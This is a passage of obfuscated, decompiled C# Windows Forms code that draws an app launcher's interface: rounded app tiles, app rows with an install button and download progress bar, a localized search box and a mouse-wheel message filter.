			SetStyle(ControlStyles.UserPaint | ControlStyles.ResizeRedraw | ControlStyles.SupportsTransparentBackColor | ControlStyles.AllPaintingInWmPaint | ControlStyles.OptimizedDoubleBuffer, value: true);
			DoubleBuffered = true;
			BackColor = _0005_0016.m__0008;
			Cursor = Cursors.Hand;
		}

		public new string _0008()
		{
			return this.m__0008;
		}

		private void _0008(string _0008)
		{
			this.m__0008 = _0008;
		}

		public new string _000E()
		{
			return this.m__000E;
		}

		private void _000E(string _0008)
		{
			this.m__000E = _0008;
		}

		public new string _0006()
		{
			return this.m__0006;
		}

		private void _0006(string _0008)
		{
			this.m__0006 = _0008;
		}

		public new Image _0008()
		{
			return _0003;
		}

		private void _0008(Image _0008)
		{
			_0003 = _0008;
		}

		public void _0008(EventHandler _0008)
		{
			EventHandler eventHandler = _0002;
			EventHandler eventHandler2;
			do
			{
				eventHandler2 = eventHandler;
				EventHandler value = (EventHandler)Delegate.Combine(eventHandler2, _0008);
				eventHandler = Interlocked.CompareExchange(ref _0002, value, eventHandler2);
			}
			while ((object)eventHandler != eventHandler2);
		}

		public void _000E(EventHandler _0008)
		{
			EventHandler eventHandler = _0002;
			EventHandler eventHandler2;
			do
			{
				eventHandler2 = eventHandler;
				EventHandler value = (EventHandler)Delegate.Remove(eventHandler2, _0008);
				eventHandler = Interlocked.CompareExchange(ref _0002, value, eventHandler2);
			}
			while ((object)eventHandler != eventHandler2);
		}

		public void _0008(string _0008, string _000E, string _0006, Image _0003)
		{
			this._0008(_0008 ?? string.Empty);
			this._000E(_000E ?? string.Empty);
			this._0006(_0006 ?? string.Empty);
			this._0008(_0003);
			Invalidate();
		}

		public void _0008(bool _0008)
		{
			if (_0005 != _0008)
			{
				_0005 = _0008;
				Invalidate();
			}
		}

		protected override void OnMouseEnter(EventArgs _0008)
		{
			_000F = true;
			Invalidate();
			base.OnMouseEnter(_0008);
		}

		protected override void OnMouseLeave(EventArgs _0008)
		{
			_000F = false;
			Invalidate();
			base.OnMouseLeave(_0008);
		}

		protected override void _0006_200A_2007_2008_2006_2000_0006(MouseEventArgs _0008)
		{
			if (_0008.Button == MouseButtons.Left && base._000E().Contains(_0008.Location))
			{
				_0002?.Invoke(this, EventArgs.Empty);
			}
			base._0006_200A_2007_2008_2006_2000_0006(_0008);
		}

		protected override void _0006_200A_2007_2008_2006_2000_000E(PaintEventArgs _0008)
		{
		}

		protected override void _0006_200A_2007_2008_2006_2000_0008(PaintEventArgs _0008)
		{
			if (base._0006() <= 2 || _0003() <= 2)
			{
				return;
			}
			Graphics graphics = _0008.Graphics;
			graphics.SmoothingMode = SmoothingMode.AntiAlias;
			graphics.TextRenderingHint = TextRenderingHint.ClearTypeGridFit;
			RectangleF rectangleF = new RectangleF(0f, 0f, base._0006(), _0003());
			Color color = (_0005 ? _0005_0016.m__0002 : (_000F ? _0005_0016.m__0003 : _0005_0016.m__0006));
			Color color2 = (_0005 ? Color.FromArgb(74, 74, 74) : _0005_0016.m__0005);
			using (GraphicsPath path = _0005_0016._0002_2004._0008(rectangleF, 10))
			{
				SolidBrush solidBrush = new SolidBrush(color);
				try
				{
					graphics.FillPath(solidBrush, path);
				}
				finally
				{
					((IDisposable)solidBrush).Dispose();
				}
			}
			using (GraphicsPath path2 = _0005_0016._0002_2004._0008(rectangleF, 10))
			{
				Pen pen = new Pen(color2, 1f);
				try
				{
					graphics.DrawPath(pen, path2);
				}
				finally
				{
					((IDisposable)pen).Dispose();
				}
			}
			float num = (float)(base._0006() - 44) / 2f;
			float num2 = 20f;
			if (this._0008() != null)
			{
				InterpolationMode interpolationMode = graphics.InterpolationMode;
				PixelOffsetMode pixelOffsetMode = graphics.PixelOffsetMode;
				graphics.InterpolationMode = InterpolationMode.HighQualityBicubic;
				graphics.PixelOffsetMode = PixelOffsetMode.HighQuality;
				graphics.DrawImage(this._0008(), num, num2, 44f, 44f);
				graphics.InterpolationMode = interpolationMode;
				graphics.PixelOffsetMode = pixelOffsetMode;
			}
			else
			{
				SolidBrush solidBrush2 = new SolidBrush(Color.FromArgb(30, 30, 30));
				try
				{
					using GraphicsPath path3 = _0005_0016._0002_2004._0008(new RectangleF(num, num2, 44f, 44f), 9);
					graphics.FillPath(solidBrush2, path3);
				}
				finally
				{
					((IDisposable)solidBrush2).Dispose();
				}
				string s = (string.IsNullOrEmpty(this._0008()) ? "?" : this._0008().Substring(0, 1).ToUpperInvariant());
				try
				{
					Font font = _0006_2006_200B._0008(16f, (_000F_0010)600);
					SizeF sizeF = graphics.MeasureString(s, font);
					SolidBrush solidBrush3 = new SolidBrush(Color.FromArgb(180, 180, 180));
					try
					{
						graphics.DrawString(s, font, solidBrush3, num + (44f - sizeF.Width) / 2f, num2 + (44f - sizeF.Height) / 2f);
					}
					finally
					{
						((IDisposable)solidBrush3).Dispose();
					}
				}
				catch
				{
				}
			}
			try
			{
				Font font2 = _0006_2006_200B._0008(11.5f, (_000F_0010)500);
				StringFormat format = new StringFormat
				{
					Alignment = StringAlignment.Center,
					LineAlignment = StringAlignment.Near,
					Trimming = StringTrimming.EllipsisCharacter,
					FormatFlags = StringFormatFlags.NoWrap
				};
				RectangleF layoutRectangle = new RectangleF(6f, num2 + 44f + 10f, base._0006() - 12, 18f);
				SolidBrush solidBrush4 = new SolidBrush(_0005_0016.m__0008_2001);
				try
				{
					graphics.DrawString(this._0008(), font2, solidBrush4, layoutRectangle, format);
				}
				finally
				{
					((IDisposable)solidBrush4).Dispose();
				}
			}
			catch
			{
			}
		}

		private static GraphicsPath _0008(RectangleF _0008, int _000E)
		{
			int num = _000E * 2;
			GraphicsPath graphicsPath = new GraphicsPath();
			graphicsPath.AddArc(_0008.X, _0008.Y, num, num, 180f, 90f);
			graphicsPath.AddArc(_0008.Right - (float)num, _0008.Y, num, num, 270f, 90f);
			graphicsPath.AddArc(_0008.Right - (float)num, _0008.Bottom - (float)num, num, num, 0f, 90f);
			graphicsPath.AddArc(_0008.X, _0008.Bottom - (float)num, num, num, 90f, 90f);
			graphicsPath.CloseFigure();
			return graphicsPath;
		}
	}

	private new sealed class _0003
	{
		public int _0008;

		public _0005_0016 _000E;

		internal void _0008(object _0008, EventArgs _000E)
		{
			if (this._000E._0005_200A != this._0008)
			{
				this._000E._0005_200A = this._0008;
				for (int i = 0; i < this._000E.m__0002_2004.Count; i++)
				{
					this._000E.m__0002_2004[i]._0008(i == this._000E._0005_200A);
				}
				this._000E._0008_2004();
				this._000E._000E_2004();
			}
		}
	}

	private sealed class _0003_2001
	{
		public int _0008;

		public _0005_0016 _000E;

		internal void _0008(object _0008, EventArgs _000E)
		{
			if (this._000E._0005_200A != this._0008)
			{
				this._000E._0005_200A = this._0008;
				for (int i = 0; i < this._000E._000F_200A.Count; i++)
				{
					this._000E._000F_200A[i]._0006(i == this._000E._0005_200A);
				}
				this._000E._000F_2004();
				if (this._000E._0008_2008.Count > 0)
				{
					this._000E._0006(0);
				}
				this._000E.m__000E_2004._000E(0);
				this._000E._0003_200A = 0f;
				this._000E._0006_200A = 0f;
				this._000E._0003_2006();
			}
		}
	}

	private sealed class _0003_2004 : _0002_2006_2004._0008
	{
		private new string m__0008 = string.Empty;

		public override string Text
		{
			get
			{
				return base.Text;
			}
			set
			{
				base.Text = value;
				Invalidate();
			}
		}

		public new string _0008()
		{
			return this.m__0008;
		}

		public void _0008(string _0008)
		{
			this.m__0008 = _0008 ?? string.Empty;
			Invalidate();
		}

		protected override void _0008_2008_2006_2000_0008(Graphics _0008)
		{
			SolidBrush solidBrush = new SolidBrush(Color.FromArgb(122, 122, 122));
			try
			{
				Font font = _0006_2006_200B._0008(10.5f, (_000F_0010)500);
				Font font2 = _0006_2006_200B._000E(11f, (_000F_0010)400);
				float num = _0005_2007_200B._0008(_0008, this.m__0008, font2);
				_0005_2007_200B._0008(_0008, _0005_2007_200B._0008(_0008, Text ?? string.Empty, font, Math.Max(1f, (float)_0006() - num - 12f), 0.8f), font, solidBrush, 0f, 1f, 0.8f);
				_0005_2007_200B._0008(_0008, this.m__0008, font2, solidBrush, (float)_0006() - num, 0f);
			}
			finally
			{
				((IDisposable)solidBrush).Dispose();
			}
		}
	}

	private new sealed class _0005
	{
		public string _0008;

		public _0005_0016 _000E;

		public EventHandler _0006;

		internal void _0008(object _0008, EventArgs _000E)
		{
			this._000E._0005_2001();
		}
	}

	private sealed class _0005_2001 : _0006_200A_2007
	{
		private new bool m__0008;

		private new bool m__000E;

		private new bool m__0006;

		private new bool m__0003;

		private new float _0002;

		private new float _0005;

		private float _000F;

		private float _0008_2001 = 1f;

		private float _000E_2001;

		private bool _0006_2001;

		private string _0003_2001 = string.Empty;

		private string _0002_2001 = string.Empty;

		private string m__0005_2001 = "Instalar";

		private Image _000F_2001;

		private EventHandler _0008_2004;

		private EventHandler _000E_2004;

		private _000E_2004 _0006_2004;

		public _0005_2001()
		{
			SetStyle(ControlStyles.UserPaint | ControlStyles.ResizeRedraw | ControlStyles.Selectable | ControlStyles.SupportsTransparentBackColor | ControlStyles.AllPaintingInWmPaint | ControlStyles.OptimizedDoubleBuffer, value: true);
			DoubleBuffered = true;
			BackColor = Color.Transparent;
			Cursor = Cursors.Default;
			base.TabStop = true;
			base.AccessibleRole = AccessibleRole.PushButton;
			_0003(58);
		}

		public new string _0008()
		{
			return _0003_2001;
		}

		public void _0008(string _0008)
		{
			_0003_2001 = _0008 ?? string.Empty;
			base.AccessibleName = _0003_2001;
			Invalidate();
		}

		public new string _000E()
		{
			return _0002_2001;
		}

		public void _000E(string _0008)
		{
			_0002_2001 = _0008;
		}

		public new string _0006()
		{
			return m__0005_2001;
		}

		public void _0006(string _0008)
		{
			m__0005_2001 = _0008;
		}

		public new Image _0008()
		{
			return _000F_2001;
		}

		public void _0008(Image _0008)
		{
			_000F_2001 = _0008;
		}

		public void _0008(EventHandler _0008)
		{
			EventHandler eventHandler = _0008_2004;
			EventHandler eventHandler2;
			do
			{
				eventHandler2 = eventHandler;
				EventHandler value = (EventHandler)Delegate.Combine(eventHandler2, _0008);
				eventHandler = Interlocked.CompareExchange(ref _0008_2004, value, eventHandler2);
			}
			while ((object)eventHandler != eventHandler2);
		}

		public void _000E(EventHandler _0008)
		{
			EventHandler eventHandler = _0008_2004;
			EventHandler eventHandler2;
			do
			{
				eventHandler2 = eventHandler;
				EventHandler value = (EventHandler)Delegate.Remove(eventHandler2, _0008);
				eventHandler = Interlocked.CompareExchange(ref _0008_2004, value, eventHandler2);
			}
			while ((object)eventHandler != eventHandler2);
		}

		public void _0006(EventHandler _0008)
		{
			EventHandler eventHandler = _000E_2004;
			EventHandler eventHandler2;
			do
			{
				eventHandler2 = eventHandler;
				EventHandler value = (EventHandler)Delegate.Combine(eventHandler2, _0008);
				eventHandler = Interlocked.CompareExchange(ref _000E_2004, value, eventHandler2);
			}
			while ((object)eventHandler != eventHandler2);
		}

		public void _0003(EventHandler _0008)
		{
			EventHandler eventHandler = _000E_2004;
			EventHandler eventHandler2;
			do
			{
				eventHandler2 = eventHandler;
				EventHandler value = (EventHandler)Delegate.Remove(eventHandler2, _0008);
				eventHandler = Interlocked.CompareExchange(ref _000E_2004, value, eventHandler2);
			}
			while ((object)eventHandler != eventHandler2);
		}

		public void _0008(_000E_2004 _0008)
		{
			_0006_2004 = _0008;
			if (!this._0008())
			{
				this.m__000E = false;
				this.m__0006 = false;
				Cursor = Cursors.Default;
			}
			Invalidate();
		}

		private new bool _0008()
		{
			if (_0006_2004 != null)
			{
				return _0006_2004._0008 == (_0008_0003)0;
			}
			return true;
		}

		private new int _0008()
		{
			Bitmap bitmap = new Bitmap(1, 1);
			try
			{
				using Graphics graphics = Graphics.FromImage(bitmap);
				return (int)Math.Ceiling(_0005_2007_200B._0008(graphics, _0006() ?? string.Empty, _0006_2006_200B._0008(12.5f, (_000F_0010)500))) + 12 + 14 + 8 + 14;
			}
			finally
			{
				((IDisposable)bitmap).Dispose();
			}
		}

		private new Rectangle _0008()
		{
			if (!_0008())
			{
				return Rectangle.Empty;
			}
			int num = _0008();
			return new Rectangle(Math.Max(0, base._0006() - num), (_0003() - 32) / 2, num, 32);
		}

		public void _0008(float _0008, bool _000E)
		{
			_0008_2001 = (_000E ? 0f : 1f);
			_000E_2001 = (_000E ? Math.Max(0f, _0008) : 0f);
			_0006_2001 = _000E;
			Invalidate();
		}

		public bool _0008(float _0008)
		{
			bool flag = false;
			bool flag2 = _0006_2001;
			flag |= _0005_0016._0008(ref _0002, (this.m__0008 || this.m__0003) ? 1f : 0f, 13f, _0008);
			flag |= _0005_0016._0008(ref _0005, (this.m__000E || this.m__0003) ? 1f : 0f, 17f, _0008);
			flag |= _0005_0016._0008(ref _000F, this.m__0006 ? 1f : 0f, 24f, _0008);
			if (_0006_2001)
			{
				if (_000E_2001 > 0f)
				{
					_000E_2001 -= _0008;
					flag = true;
				}
				else
				{
					_0008_2001 = Math.Min(1f, _0008_2001 + _0008 * 5.4f);
					_0006_2001 = _0008_2001 < 1f;
					flag |= _0006_2001;
				}
			}
			if (flag || flag2)
			{
				Invalidate();
			}
			return flag;
		}

		private new void _0008()
		{
			_000E_2004?.Invoke(this, EventArgs.Empty);
		}

		protected override void OnMouseEnter(EventArgs _0008)
		{
			this.m__0008 = true;
			this._0008();
			base.OnMouseEnter(_0008);
		}

		protected override void OnMouseLeave(EventArgs _0008)
		{
			this.m__0008 = false;
			this.m__000E = false;
			this.m__0006 = false;
			Cursor = Cursors.Default;
			this._0008();
			base.OnMouseLeave(_0008);
		}

		protected override void _0006_200A_2007_2008_2006_2000_0008(MouseEventArgs _0008)
		{
			bool flag = this._0008().Contains(_0008.Location);
			if (this.m__000E != flag)
			{
				this.m__000E = flag;
				Cursor = (flag ? Cursors.Hand : Cursors.Default);
				this._0008();
			}
			base._0006_200A_2007_2008_2006_2000_0008(_0008);
		}

		protected override void _0006_200A_2007_2008_2006_2000_000E(MouseEventArgs _0008)
		{
			if (_0008.Button == MouseButtons.Left && this._0008().Contains(_0008.Location))
			{
				this.m__0006 = true;
				this._0008();
			}
			base._0006_200A_2007_2008_2006_2000_000E(_0008);
		}

		protected override void _0006_200A_2007_2008_2006_2000_0006(MouseEventArgs _0008)
		{
			bool num = _0008.Button == MouseButtons.Left && this._0008().Contains(_0008.Location);
			this.m__0006 = false;
			this._0008();
			if (num)
			{
				Focus();
				_0008_2004?.Invoke(this, EventArgs.Empty);
			}
			base._0006_200A_2007_2008_2006_2000_0006(_0008);
		}

		protected override void OnKeyDown(KeyEventArgs _0008)
		{
			if ((_0008.KeyCode == Keys.Return || _0008.KeyCode == Keys.Space) && this._0008())
			{
				_0008_2004?.Invoke(this, EventArgs.Empty);
				_0008.Handled = true;
			}
			base.OnKeyDown(_0008);
		}

		protected override void OnGotFocus(EventArgs _0008)
		{
			this.m__0003 = true;
			this._0008();
			base.OnGotFocus(_0008);
		}

		protected override void OnLostFocus(EventArgs _0008)
		{
			this.m__0003 = false;
			this._0008();
			base.OnLostFocus(_0008);
		}

		private new Color _0008()
		{
			Color result = base.Parent?.BackColor ?? _0005_0016.m__0008;
			if (result.A != byte.MaxValue)
			{
				return _0005_0016.m__0008;
			}
			return result;
		}

		protected override void _0006_200A_2007_2008_2006_2000_000E(PaintEventArgs _0008)
		{
			_0008.Graphics.Clear(this._0008());
		}

		protected override void _0006_200A_2007_2008_2006_2000_0008(PaintEventArgs _0008)
		{
			if (base._0006() < 2 || _0003() < 2)
			{
				return;
			}
			Graphics graphics = _0008.Graphics;
			graphics.SmoothingMode = SmoothingMode.AntiAlias;
			graphics.TextRenderingHint = TextRenderingHint.ClearTypeGridFit;
			float num = _0005_0016._0008(_0008_2001);
			int num2 = (int)Math.Round(255f * num);
			float num3 = (1f - num) * 12f;
			Pen pen = new Pen(_0005_0016._0008(_0005_0016.m__000F, Math.Max(20, num2)), 1f);
			try
			{
				graphics.DrawLine(pen, 0, _0003() - 1, base._0006(), _0003() - 1);
			}
			finally
			{
				((IDisposable)pen).Dispose();
			}
			float num4 = num3;
			float num5 = ((float)_0003() - 34f) / 2f;
			if (this._0008() != null)
			{
				InterpolationMode interpolationMode = graphics.InterpolationMode;
				PixelOffsetMode pixelOffsetMode = graphics.PixelOffsetMode;
				graphics.InterpolationMode = InterpolationMode.HighQualityBicubic;
				graphics.PixelOffsetMode = PixelOffsetMode.HighQuality;
				_0005_0016._0005_2001._0008(graphics, this._0008(), new RectangleF(num4, num5, 34f, 34f), (float)num2 / 255f);
				graphics.InterpolationMode = interpolationMode;
				graphics.PixelOffsetMode = pixelOffsetMode;
			}
			else
			{
				using GraphicsPath path = _0005_0016._0005_2001._0008(new RectangleF(num4 + 0.5f, num5 + 0.5f, 33f, 33f), 8f);
				Pen pen2 = new Pen(_0005_0016._0008(Color.FromArgb(38, 38, 38), num2), 1f);
				try
				{
					graphics.DrawPath(pen2, path);
				}
				finally
				{
					((IDisposable)pen2).Dispose();
				}
			}
			float num6 = 48f + num3;
			float num7 = Math.Max(num6 + 40f, (float)base._0006() - 140f - 16f);
			Font font = _0006_2006_200B._0008(13.5f, (_000F_0010)400);
			Font font2 = _0006_2006_200B._0008(12f, (_000F_0010)400);
			float num8 = _0005_2007_200B._0008(graphics, font);
			float num9 = _0005_2007_200B._0008(graphics, font2);
			float num10 = ((float)_0003() - (num8 + 1f + num9)) / 2f;
			SolidBrush solidBrush = new SolidBrush(_0005_0016._0008(_0005_0016.m__0008_2001, num2));
			try
			{
				_0005_2007_200B._0008(graphics, _0005_2007_200B._0008(graphics, this._0008(), font, num7 - num6, 0f), font, solidBrush, num6, num10);
			}
			finally
			{
				((IDisposable)solidBrush).Dispose();
			}
			SolidBrush solidBrush2 = new SolidBrush(_0005_0016._0008(Color.FromArgb(140, 140, 140), num2));
			try
			{
				_0005_2007_200B._0008(graphics, _0005_2007_200B._0008(graphics, _000E() ?? string.Empty, font2, num7 - num6, 0f), font2, solidBrush2, num6, num10 + num8 + 1f);
			}
			finally
			{
				((IDisposable)solidBrush2).Dispose();
			}
			if (this._0008())
			{
				this._0008(graphics, num2);
			}
			else if (_0006_2004._0008 == (_0008_0003)1)
			{
				this._0008(graphics, num2, 140f);
			}
			else
			{
				_000E(graphics, num2);
			}
			if (!this.m__0003 || !this._0008())
			{
				return;
			}
			Rectangle rectangle = this._0008();
			using GraphicsPath path2 = _0005_0016._0005_2001._0008(new RectangleF((float)rectangle.X + 2.5f, (float)rectangle.Y + 2.5f, rectangle.Width - 5, rectangle.Height - 5), 3f);
			Pen pen3 = new Pen(_0005_0016._0008(Color.FromArgb(170, 170, 170), num2), 1f);
			try
			{
				graphics.DrawPath(pen3, path2);
			}
			finally
			{
				((IDisposable)pen3).Dispose();
			}
		}

		private void _0008(Graphics _0008, int _000E)
		{
			Rectangle rectangle = this._0008();
			RectangleF rectangleF = new RectangleF((float)rectangle.X + 0.5f, (float)rectangle.Y + 0.5f + _000F * 0.5f, (float)rectangle.Width - 1f, (float)rectangle.Height - 1f);
			Color color = _0005_0016._0008(Color.FromArgb(22, 22, 22), Color.FromArgb(30, 30, 30), _0005);
			Color color2 = _0005_0016._0008(Color.FromArgb(38, 38, 38), Color.FromArgb(64, 64, 64), _0005);
			using (GraphicsPath path = _0005_0016._0005_2001._0008(rectangleF, 4f))
			{
				SolidBrush solidBrush = new SolidBrush(_0005_0016._0008(color, _000E));
				try
				{
					_0008.FillPath(solidBrush, path);
				}
				finally
				{
					((IDisposable)solidBrush).Dispose();
				}
				Pen pen = new Pen(_0005_0016._0008(color2, _000E), 1f);
				try
				{
					_0008.DrawPath(pen, path);
				}
				finally
				{
					((IDisposable)pen).Dispose();
				}
			}
			Color color3 = _0005_0016._0008(_0005_0016.m__0008_2001, _000E);
			float num = rectangleF.Y + rectangleF.Height / 2f;
			float num2 = rectangleF.X + 12f;
			using (Pen pen2 = new Pen(color3, 1.6f)
			{
				StartCap = LineCap.Round,
				EndCap = LineCap.Round,
				LineJoin = LineJoin.Round
			})
			{
				_0008.DrawLine(pen2, num2 + 7f, num - 6f, num2 + 7f, num + 2.5f);
				_0008.DrawLines(pen2, new PointF[3]
				{
					new PointF(num2 + 3.5f, num - 0.5f),
					new PointF(num2 + 7f, num + 3f),
					new PointF(num2 + 10.5f, num - 0.5f)
				});
				_0008.DrawLine(pen2, num2 + 1.5f, num + 6f, num2 + 12.5f, num + 6f);
			}
			Font font = _0006_2006_200B._0008(12.5f, (_000F_0010)500);
			SolidBrush solidBrush2 = new SolidBrush(color3);
			try
			{
				_0005_2007_200B._0008(_0008, _0006() ?? string.Empty, font, solidBrush2, num2 + 14f + 8f, num - _0005_2007_200B._0008(_0008, font) / 2f);
			}
			finally
			{
				((IDisposable)solidBrush2).Dispose();
			}
		}

		private void _0008(Graphics _0008, int _000E, float _0006)
		{
			Font font = _0006_2006_200B._0008(12f, (_000F_0010)400);
			float num = _0005_2007_200B._0008(_0008, font);
			float num2 = ((float)_0003() - (num + 6f + 3f)) / 2f;
			string text = _0006_2004._0006 ?? string.Empty;
			float num3 = _0005_2007_200B._0008(_0008, text, font);
			SolidBrush solidBrush = new SolidBrush(_0005_0016._0008(Color.FromArgb(189, 189, 189), _000E));
			try
			{
				_0005_2007_200B._0008(_0008, text, font, solidBrush, (float)base._0006() - num3, num2);
			}
			finally
			{
				((IDisposable)solidBrush).Dispose();
			}
			float num4 = num2 + num + 6f;
			SolidBrush solidBrush2 = new SolidBrush(_0005_0016._0008(Color.FromArgb(38, 38, 38), _000E));
			try
			{
				_0008.FillRectangle(solidBrush2, (float)base._0006() - _0006, num4, _0006, 3f);
			}
			finally
			{
				((IDisposable)solidBrush2).Dispose();
			}
			SolidBrush solidBrush3 = new SolidBrush(_0005_0016._0008(_0005_0016.m__0008_2001, _000E));
			try
			{
				_0008.FillRectangle(solidBrush3, (float)base._0006() - _0006, num4, Math.Max(2f, _0006 * _0006_2004._000E), 3f);
			}
			finally
			{
				((IDisposable)solidBrush3).Dispose();
			}
		}

		private void _000E(Graphics _0008, int _000E)
		{
			Font font = _0006_2006_200B._0008(12.5f, (_000F_0010)400);
			string text = _0006_2007_2002._0008("Installer opened", "Instalador aberto", "Instalador abierto");
			float num = _0005_2007_200B._0008(_0008, text, font);
			float num2 = _0005_2007_200B._0008(_0008, font);
			float num3 = (float)base._0006() - num;
			float num4 = (float)_0003() / 2f;
			Color color = _0005_0016._0008(Color.FromArgb(189, 189, 189), _000E);
			SolidBrush solidBrush = new SolidBrush(color);
			try
			{
				_0005_2007_200B._0008(_0008, text, font, solidBrush, num3, num4 - num2 / 2f);
			}
			finally
			{
				((IDisposable)solidBrush).Dispose();
			}
			using Pen pen = new Pen(color, 1.8f)
			{
				StartCap = LineCap.Round,
				EndCap = LineCap.Round,
				LineJoin = LineJoin.Round
			};
			_0008.DrawLines(pen, new PointF[3]
			{
				new PointF(num3 - 16f, num4),
				new PointF(num3 - 12f, num4 + 4f),
				new PointF(num3 - 5f, num4 - 4f)
			});
		}

		private static GraphicsPath _0008(RectangleF _0008, float _000E)
		{
			return _0005_2007_200B._0008(_0008, _000E);
		}

		private static void _0008(Graphics _0008, Image _000E, RectangleF _0006, float _0003)
		{
			if (_0003 >= 0.999f)
			{
				_0008.DrawImage(_000E, _0006);
				return;
			}
			_0003 = Math.Max(0f, Math.Min(1f, _0003));
			ImageAttributes imageAttributes = new ImageAttributes();
			try
			{
				ColorMatrix newColorMatrix = new ColorMatrix
				{
					Matrix33 = _0003
				};
				imageAttributes.SetColorMatrix(newColorMatrix, ColorMatrixFlag.Default, ColorAdjustType.Bitmap);
				Rectangle destRect = Rectangle.Round(_0006);
				_0008.DrawImage(_000E, destRect, 0, 0, _000E.Width, _000E.Height, GraphicsUnit.Pixel, imageAttributes);
			}
			finally
			{
				((IDisposable)imageAttributes).Dispose();
			}
		}
	}

	private sealed class _0005_2004 : IMessageFilter
	{
		private readonly _0005_0016 _0008;

		public _0005_2004(_0005_0016 _0008)
		{
			this._0008 = _0008;
		}

		public bool PreFilterMessage(ref Message _0008)
		{
			if (_0008.Msg != 522)
			{
				return false;
			}
			if (this._0008 == null || this._0008.IsDisposed)
			{
				return false;
			}
			if (!this._0008.Visible || !this._0008.IsHandleCreated)
			{
				return false;
			}
			if (this._0008.m__0008_2004 == null)
			{
				return false;
			}
			Point position = Cursor.Position;
			if (!this._0008.m__0008_2004.RectangleToScreen(this._0008.m__0008_2004._000E()).Contains(position))
			{
				return false;
			}
			Control topLevelControl = this._0008.TopLevelControl;
			if (topLevelControl == null || !topLevelControl.Visible)
			{
				return false;
			}
			int num = (short)(_0008.WParam.ToInt64() >> 16);
			this._0008._0003(num);
			return true;
		}
	}

	private new sealed class _0006
	{
		public _0005_0016 _0008;

		public string _000E;

		internal void _0008(float _0008, string _000E)
		{
			this._0008._0008(this._000E, (_0008_0003)1, _0008, _0005_0016._0008(_0008, _000E));
		}

		internal void _0008(bool _0008)
		{
			this._0008._0008(_000E, _0008 ? ((_0008_0003)2) : ((_0008_0003)0), _0008 ? 1f : 0f, string.Empty);
		}
	}

	private sealed class _0006_2001
	{
		public System.Windows.Forms.Timer _0008;

		public _000E_2001 _000E;

		internal void _0008(object _0008, EventArgs _000E)
		{
			this._0008.Stop();
			this._0008.Dispose();
			if (this._000E._0008._000F_2003.TryGetValue(this._000E._000E, out var value) && value._0008 == (_0008_0003)2)
			{
				this._000E._0008._0008(this._000E._000E, (_0008_0003)0, 0f, string.Empty);
			}
		}
	}

	private sealed class _0006_2004 : _0002_2005_2002
	{
		private new readonly _0003_2005_2002 m__0008;

		private new readonly _000E_2005_2002 m__000E;

		private new string m__0006 = string.Empty;

		private new bool m__0003;

		private new float m__0002;

		private new float m__0005;

		private float m__000F = 1f;

		private EventHandler m__0008_2001;

		private EventHandler m__000E_2001;

		private static readonly Color m__0006_2001 = Color.FromArgb(18, 18, 18);

		public _0006_2004()
		{
			SetStyle(ControlStyles.UserPaint | ControlStyles.ResizeRedraw | ControlStyles.AllPaintingInWmPaint | ControlStyles.OptimizedDoubleBuffer, value: true);
			DoubleBuffered = true;
			BackColor = _0005_0016.m__0008;
			_0003(36);
			_0003_2005_2002 obj = new _0003_2005_2002();
			obj.BorderStyle = BorderStyle.None;
			obj.BackColor = _0005_0016._0006_2004.m__0006_2001;
			obj.ForeColor = _0005_0016.m__0008_2001;
			obj._0008(_0006_2006_200B._0008(13f, (_000F_0010)400));
			obj._0008(new Point(36, 9));
			obj.TabIndex = 0;
			this.m__0008 = obj;
			this.m__0008.TextChanged += _0008;
			this.m__0008.HandleCreated += _000E;
			this.m__0008.GotFocus += _0006;
			this.m__0008.LostFocus += _0003;
			this.m__0008.MouseEnter += _0002;
			this.m__0008.MouseLeave += _0005;
			base.Controls.Add(this.m__0008);
			_000E_2005_2002 obj2 = new _000E_2005_2002();
			obj2.Text = string.Empty;
			obj2._0008(_0006_2006_200B._0008(13f, (_000F_0010)400));
			obj2.ForeColor = Color.FromArgb(106, 106, 106);
			obj2.BackColor = _0005_0016._0006_2004.m__0006_2001;
			obj2.AutoSize = false;
			obj2._0008(new Point(36, 9));
			obj2.Cursor = Cursors.IBeam;
			obj2.Visible = false;
			this.m__000E = obj2;
			this.m__000E.Click += _000F;
			this.m__000E.MouseEnter += _0008_2001;
			this.m__000E.MouseLeave += _000E_2001;
			base.Controls.Add(this.m__000E);
			this.m__000E.BringToFront();
			base.Click += _0006_2001;
			base.AccessibleRole = AccessibleRole.Text;
			base.AccessibleName = _0006_2007_2002._0008("Search app", "Buscar aplicativo", "Buscar aplicación");
		}

		[DllImport("user32.dll", CharSet = CharSet.Unicode, EntryPoint = "SendMessage")]
		private static extern IntPtr _0008(IntPtr _0008, int _000E, IntPtr _0006, string _0003);

		public void _0008(EventHandler _0008)
		{
			EventHandler eventHandler = this.m__0008_2001;
			EventHandler eventHandler2;
			do
			{
				eventHandler2 = eventHandler;
				EventHandler value = (EventHandler)Delegate.Combine(eventHandler2, _0008);
				eventHandler = Interlocked.CompareExchange(ref this.m__0008_2001, value, eventHandler2);
			}
			while ((object)eventHandler != eventHandler2);
		}

		public void _000E(EventHandler _0008)
		{
			EventHandler eventHandler = this.m__0008_2001;
			EventHandler eventHandler2;
			do
			{
				eventHandler2 = eventHandler;
				EventHandler value = (EventHandler)Delegate.Remove(eventHandler2, _0008);
				eventHandler = Interlocked.CompareExchange(ref this.m__0008_2001, value, eventHandler2);
			}
			while ((object)eventHandler != eventHandler2);
		}

		public void _0006(EventHandler _0008)
		{
			EventHandler eventHandler = this.m__000E_2001;
			EventHandler eventHandler2;
			do
			{
				eventHandler2 = eventHandler;
				EventHandler value = (EventHandler)Delegate.Combine(eventHandler2, _0008);
				eventHandler = Interlocked.CompareExchange(ref this.m__000E_2001, value, eventHandler2);
			}
			while ((object)eventHandler != eventHandler2);
		}

		public void _0003(EventHandler _0008)
		{
			EventHandler eventHandler = this.m__000E_2001;
			EventHandler eventHandler2;
			do
			{
				eventHandler2 = eventHandler;
				EventHandler value = (EventHandler)Delegate.Remove(eventHandler2, _0008);
				eventHandler = Interlocked.CompareExchange(ref this.m__000E_2001, value, eventHandler2);
			}
			while ((object)eventHandler != eventHandler2);
		}

		public new string _0008()
		{
			return this.m__0008.Text ?? string.Empty;
		}

		public new string _000E()
		{
			return this.m__0006;
		}

		public void _0008(string _0008)
		{
			this.m__0006 = _0008 ?? string.Empty;
			this.m__000E.Text = this.m__0006;
			_0006();
		}

		public new void _0008()
		{
			this.m__000F = 0f;
			Invalidate();
		}

		public new void _000E()
		{
			this.m__000F = 1f;
			Invalidate();
		}

		public bool _0008(float _0008)
		{
			bool flag = false;
			float num = ((this.m__0008.Focused || this.m__0008.TextLength > 0) ? 1f : 0f);
			flag |= _0005_0016._0008(ref this.m__0002, num, 14f, _0008);
